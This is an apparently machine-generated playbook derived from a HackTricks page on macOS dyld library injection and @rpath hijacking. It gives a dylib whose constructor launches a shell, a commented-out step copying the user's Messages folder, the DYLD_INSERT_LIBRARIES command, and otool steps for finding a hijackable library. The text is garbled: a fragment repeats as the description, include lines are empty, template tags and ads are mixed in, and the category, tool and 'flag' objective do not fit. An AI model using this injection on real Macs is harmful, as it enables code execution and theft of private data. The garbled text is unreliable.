# macOS Dyld Hijacking & DYLD\ INSERT\ LIBRARIES

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BEE6E84F24F6BD4F`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-dyld-hijacking-and-dyld_insert_libraries.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-dyld-hijacking-and-dyld_insert_libraries.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `log_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

Library to inject to execute a shell: Binary to attack: Injection:

## Concept

Library to inject to execute a shell: Binary to attack: Injection:

## Objective

Reproduce the documented solution for macOS Dyld Hijacking & DYLD\ INSERT\ LIBRARIES and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- DYLD\_INSERT\_LIBRARIES Basic example
- DYLD\_INSERT\_LIBRARIES Basic example (command 2)
- DYLD\_INSERT\_LIBRARIES Basic example (command 3)
- Dyld Hijacking Example

## Tools

burpsuite

## Phases

### analysis: DYLD\_INSERT\_LIBRARIES Basic example

Library to inject to execute a shell: Binary to attack: Injection:

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include 
#include 
#include 
#include 
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

### analysis: DYLD\_INSERT\_LIBRARIES Basic example (command 2)

Library to inject to execute a shell: Binary to attack: Injection:

```c
// gcc hello.c -o hello
#include 

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

### analysis: DYLD\_INSERT\_LIBRARIES Basic example (command 3)

Library to inject to execute a shell: Binary to attack: Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

### analysis: Dyld Hijacking Example

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

### analysis: Dyld Hijacking Example (command 2)

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
# Check librareis loaded using @rapth and the used versions
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

### analysis: Dyld Hijacking Example (command 3)

The targeted vulnerable binary is /Applications/VulnDyld.app/Contents/Resources/lib/binary. {% tabs %} {% tab title="entitlements" %} codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary" [...]com.apple.security.cs.disable-library-validation[...] {% endtab %} {% tab title="LC_RPATH" %} {% code overflow="wrap" %} {% endtab %} {% tab title="@rpath" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} With the previous info we know that it's not checking the

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

### analysis: Bigger Scale

If you are planing on trying to inject libraries in unexpected binaries you could check the event messages to find out when the library is loaded inside a process (in this case remove the printf and the /bin/bash execution). Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag D

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-dyld-hijacking-and-dyld_insert_libraries.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-dyld-hijacking-and-dyld_insert_libraries.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
